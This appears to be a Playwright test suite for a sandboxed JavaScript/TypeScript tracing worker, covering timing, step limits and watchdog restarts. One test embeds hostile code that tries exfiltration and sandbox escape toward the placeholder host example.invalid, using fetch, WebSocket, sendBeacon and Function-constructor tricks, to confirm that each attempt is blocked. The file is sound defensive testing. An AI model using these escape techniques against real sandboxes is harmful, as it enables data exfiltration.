import { expect, test } from '@playwright/test';
import { PRESET, choosePreset, openApp, pyodideState, restarts, runTrace, summary, trackExternalRequests } from './helpers';

test.describe('JS/TS AST Worker (FALSIFY-01a)', () => {
  test('traces Hunt 1 Run A in under 100 ms and flags the N+1 hotspot; Run B is clean', async ({ page }) => {
    await openApp(page);
    await choosePreset(page, PRESET.hunt1A);
    await runTrace(page);
    const a = await summary(page);
    expect(a.hotspots).toBeGreaterThan(0);
    expect(a.text).toContain('priceCart');
    const workerMs = Number(await page.getByTestId('run-status').getAttribute('data-worker-ms'));
    test.info().annotations.push({ type: 'js-worker-ms', description: String(workerMs) });
    expect(workerMs).toBeLessThan(100);

    await choosePreset(page, PRESET.hunt1B);
    await runTrace(page);
    const b = await summary(page);
    expect(b.hotspots).toBe(0);
    expect(b.events).toBeLessThan(a.events);
  });

  test('TypeScript is type-stripped and traced; a warm run is under 100 ms', async ({ page }) => {
    await openApp(page);
    await choosePreset(page, PRESET.ts);
    await runTrace(page); // first run loads the lazy typescript chunk
    const cold = Number(await page.getByTestId('run-status').getAttribute('data-worker-ms'));
    await runTrace(page);
    const warm = Number(await page.getByTestId('run-status').getAttribute('data-worker-ms'));
    test.info().annotations.push({ type: 'ts-cold-ms', description: String(cold) });
    test.info().annotations.push({ type: 'ts-warm-ms', description: String(warm) });
    const s = await summary(page);
    expect(s.text).toMatch(/Traced \d+ steps/);
    await expect(page.getByTestId('trace-treegrid').getByRole('row').filter({ hasText: 'total' }).first()).toBeVisible();
    expect(warm).toBeLessThan(100);
  });

  test('network and escape surfaces are blocked inside the Worker with 0 outbound requests', async ({ page }) => {
    await openApp(page);
    await pyodideState(page); // let the legitimate Pyodide warm-up downloads finish; only runs are measured
    const external = trackExternalRequests(page);
    const hostile = `
const attempts = [];
function attempt(name, fn) {
  try { const r = fn(); attempts.push(name + ':ESCAPED(' + typeof r + ')'); }
  catch (e) { attempts.push(name + ':blocked'); }
}
attempt('fetch', () => fetch('https://example.invalid/exfil'));
attempt('xhr', () => { const x = new XMLHttpRequest(); x.open('GET', 'https://example.invalid/xhr'); x.send(); return x; });
attempt('websocket', () => new WebSocket('wss://example.invalid/ws'));
attempt('eventsource', () => new EventSource('https://example.invalid/es'));
attempt('importScripts', () => importScripts('https://example.invalid/a.js'));
attempt('navigator', () => navigator.sendBeacon('https://example.invalid/b', 'x'));
attempt('fnCtorFetch', () => Function('return fetch')()('https://example.invalid/ctor'));
attempt('fnCtorThis', () => Function('return this')().fetch('https://example.invalid/this'));
attempt('arrowCtor', () => (() => {}).constructor('return fetch')()('https://example.invalid/arrow'));
attempt('nestedWorker', () => new Worker('data:text/javascript,fetch("https://example.invalid/nested")'));
attempt('postMessage', () => postMessage({ type: 'result' }));
attempt('selfPost', () => Function('return this')().postMessage({ type: 'result' }));
throw new Error('ATTEMPTS ' + attempts.join(','));
`;
    await page.locator('#code-input').fill(hostile);
    await runTrace(page);
    const err = await page.getByTestId('user-error').textContent();
    const names = ['fetch', 'xhr', 'websocket', 'eventsource', 'importScripts', 'navigator', 'fnCtorFetch', 'fnCtorThis', 'arrowCtor', 'nestedWorker', 'postMessage', 'selfPost'];
    for (const n of names) expect(err, n).toContain(`${n}:blocked`);
    expect(err).not.toContain('ESCAPED');
    await page.waitForTimeout(500);
    expect(external.urls.filter((u) => u.includes('example.invalid'))).toEqual([]);
    expect(external.urls).toEqual([]);
  });

  test('dynamic import() is rejected before execution', async ({ page }) => {
    await openApp(page);
    await page.locator('#code-input').fill(`import('https://example.invalid/x.js');`);
    await runTrace(page);
    await expect(page.getByTestId('run-error')).toContainText('Dynamic import');
  });

  test('while(true) halts at maxSteps with a TraceLimitExceeded frame, and the app keeps working', async ({ page }) => {
    await openApp(page);
    await choosePreset(page, PRESET.stressLoop);
    await runTrace(page);
    const s = await summary(page);
    expect(s.halted).toBe(true);
    expect(s.events).toBeLessThanOrEqual(5000);
    expect(s.text).toContain('TraceLimitExceeded');
    await expect(page.getByTestId('limit-banner')).toBeVisible();
    expect(await restarts(page)).toBe(0);

    await choosePreset(page, PRESET.hunt1A);
    await runTrace(page);
    expect((await summary(page)).halted).toBe(false);
  });

  test('uninstrumented native busy work is killed by the 2500 ms watchdog and a clean Worker respawns', async ({ page }) => {
    await openApp(page);
    await choosePreset(page, PRESET.stressRegex);
    const wall = await runTrace(page, 30_000);
    test.info().annotations.push({ type: 'watchdog-wall-ms', description: String(wall) });
    expect(wall).toBeGreaterThanOrEqual(2400);
    expect(wall).toBeLessThan(5000);
    await expect(page.getByTestId('run-status')).toHaveAttribute('data-watchdog', 'true');
    const s = await summary(page);
    expect(s.halted).toBe(true);
    expect(await restarts(page)).toBe(1);

    await choosePreset(page, PRESET.hunt1A);
    await runTrace(page);
    await expect(page.getByTestId('run-status')).toHaveAttribute('data-watchdog', 'false');
    expect((await summary(page)).hotspots).toBeGreaterThan(0);
    expect(await restarts(page)).toBe(1);
  });
});
